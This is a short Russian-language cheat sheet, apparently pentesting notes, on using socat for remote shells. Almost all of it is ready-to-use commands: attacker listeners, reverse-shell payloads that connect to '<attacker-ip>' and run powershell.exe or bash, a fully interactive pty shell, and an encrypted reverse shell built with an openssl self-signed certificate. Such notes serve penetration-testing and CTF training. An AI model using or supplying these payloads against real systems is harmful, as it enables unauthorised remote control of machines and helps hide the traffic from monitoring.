# socat

*****

### Listeners для различных видов shell:

Базовый listener (не стабильный): 
```Bash
socat TCP-L:<port> -
```
Полноценный listener:
```Bash
# Применимо только к Linux машинам
socat TCP-L:<port> FILE:`tty`,raw,echo=0
```

### Socat Payloads

Для базового listener:

```Bash title="Для Windows машин"
socat TCP:<LOCAL-IP>:<LOCAL-PORT> EXEC:powershell.exe,pipes
```

```Bash title="Для Linux машин"
socat TCP:<LOCAL-IP>:<LOCAL-PORT> EXEC:"bash -li"
```

Для продвинутого listener:

```Bash
socat TCP:<attacker-ip>:<attacker-port> \
EXEC:"bash -li",pty,stderr,sigint,setsid,sane
```

### Socat encrypted Shell
В socat есть возможность создания шифрованного канала:

Генерируются ключ `shell.key`, самоподписанный сертификат `shell.crt` и сертификат на ключ `cert.pem` 

```Bash
openssl req --newkey rsa:2048 \
-nodes \
-keyout shell.key \
-x509 \
-days 362 \
-out shell.crt

cat shell.key shell.crt > shell.pem
```
Далее как полноценном listener:

```Bash
socat OPENSSL-LISTEN:<port>,cert=shell.pem,verify=0 FILE:`tty`,raw,echo=0
```

Для обратного соединения:

```Bash
socat OPENSSL:<LOCAL-IP>:<LOCAL-PORT>,verify=0 EXEC:/bin/bash
```